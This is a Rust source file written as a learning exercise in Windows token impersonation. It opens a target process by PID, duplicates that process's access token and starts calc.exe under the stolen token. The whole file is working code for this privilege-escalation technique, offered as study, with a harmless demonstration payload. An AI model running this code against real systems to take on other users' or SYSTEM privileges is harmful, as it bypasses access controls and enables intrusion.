// inspo: https://0x00-0x00.github.io/research/2018/10/17/Windows-API-and-Impersonation-Part1.html
// Intention:
// Learning Windows API and getting comfy with interacting with it from Rust.
// None of that C/C++ stuff. Too easy. (kappa)
// Step-by-step, I think:
// 1. Take the PID of another process. (OpenProcess)
// 2. Get that process's token. (OpenProcessToken, DuplicateTokenEx)
//      a. Note that this call (DuplicateTokenEx) requires Impersonation. 
// 3. Spawn a new process with the stolen token. (CreateProcessWithTokenW)

use std::ffi::c_void;
use std::ptr::{null, null_mut};

use windows_sys::core::PCWSTR;
use windows_sys::Win32::Foundation::{CloseHandle, GetLastError, WIN32_ERROR};
use windows_sys::Win32::System::Diagnostics::Debug::{FormatMessageW, FORMAT_MESSAGE_FROM_SYSTEM};
use windows_sys::Win32::System::SystemServices::MAXIMUM_ALLOWED;
use windows_sys::Win32::System::Threading::{CreateProcessWithTokenW, OpenProcess, OpenProcessToken, CREATE_NEW_CONSOLE, LOGON_NETCREDENTIALS_ONLY, PROCESS_INFORMATION, PROCESS_QUERY_INFORMATION, STARTUPINFOW};
use windows_sys::Win32::Security::{DuplicateTokenEx, SecurityImpersonation, TokenPrimary, TOKEN_IMPERSONATE, TOKEN_QUERY};

#[allow(non_snake_case)]
fn main() {
    let args: Vec<String> = std::env::args().collect();
    
    if args.len() == 1 {
        println!("Supply the PID of the process to impersonate.");
        println!("Usage: {} <pid>", args[0]);
        return;
    }
    let pid: u32 = args.last().unwrap().parse().unwrap();

    unsafe {
        // First argument is the Desired Access we want:
        // https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights
        // We want to read the token, so we can use PROCESS_QUERY_INFORMATION from that list ^.
        let hProcess: *mut c_void = OpenProcess(PROCESS_QUERY_INFORMATION, 0, pid);

        if hProcess.is_null() {
            // Guess we can do some nicer error handling:
            // https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-getlasterror
            print_last_error();
            return;
        }

        // Again need to specify what access we want to the token:
        // https://learn.microsoft.com/en-us/windows/win32/secauthz/access-rights-for-access-token-objects
        let mut hToken: *mut c_void = null_mut(); 
        if OpenProcessToken(hProcess, TOKEN_QUERY | TOKEN_IMPERSONATE, &mut hToken) == 0 {
            println!("Failed to get a handle on the token.");
            print_last_error();
            return;
        }

        // https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-duplicatetokenex
        // The MAXIMUM_ALLOWED parameter isn't actually a token-specific thing, i.e. it's not in the lists linked above.
        // https://learn.microsoft.com/en-us/windows/win32/secauthz/requesting-access-rights-to-an-object
        // _Alternatively, use the MAXIMUM_ALLOWED constant to request that the object be opened with all the access rights that are valid for the caller._
        // For the CreateProcessWithTokenW call, we need:
        // _The handle must have the TOKEN_QUERY, TOKEN_DUPLICATE, and TOKEN_ASSIGN_PRIMARY access rights._
        // This is also where we require Impesonation:
        // https://learn.microsoft.com/en-us/windows/win32/api/winnt/ne-winnt-security_impersonation_level
        let mut hImpersonated: *mut c_void = null_mut();
        if DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, null(), SecurityImpersonation, TokenPrimary, &mut hImpersonated) == 0 {
            println!("Failed to dupe token.");
            print_last_error();
            return;
        }
        
        // https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw
        let appname: PCWSTR = "calc.exe\0".encode_utf16().collect::<Vec<u16>>().as_ptr();
        let mut hsi: STARTUPINFOW = std::mem::zeroed();
        hsi.cb = std::mem::size_of::<STARTUPINFOW>() as u32;

        let mut hpi: PROCESS_INFORMATION = std::mem::zeroed();

        if CreateProcessWithTokenW(
            hImpersonated, 
            LOGON_NETCREDENTIALS_ONLY, 
            appname, 
            null_mut(), 
            CREATE_NEW_CONSOLE, 
            null(), 
            null(),
            &mut hsi,
            &mut hpi
        ) == 0 {
            println!("Failed to create process.");
            print_last_error();
            return;
        }

        // Cleanup
        // https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-closehandleh
        if CloseHandle(hpi.hProcess) == 0 {
            println!("Failed to close Impersonated Process handle.");
            print_last_error();
            return;
        } 
        if CloseHandle(hpi.hThread) == 0 {
            println!("Failed to close Impersonated Process handle.");
            print_last_error();
            return;
        } 
        if CloseHandle(hImpersonated) == 0 {
            println!("Failed to close Process handle.");
            print_last_error();
            return;
        } 
        if CloseHandle(hToken) == 0 {
            println!("Failed to close Token handle.");
            print_last_error();
            return;
        }
        if CloseHandle(hProcess) == 0 {
            println!("Failed to close Process handle.");
            print_last_error();
            return;
        } 
        println!("Closed handles.");
    }
}

fn print_last_error() {
    unsafe {
        let err: WIN32_ERROR = GetLastError();
        let mut buf = [0u16; 512];
        let len = FormatMessageW(FORMAT_MESSAGE_FROM_SYSTEM,
            null(),
            err,
            0,
            buf.as_mut_ptr(),
            buf.len() as u32,
            null_mut()
        );
        let msg = String::from_utf16_lossy(&buf[..len as usize]);
        println!("Error {}: {}", err, msg.trim());
    }
}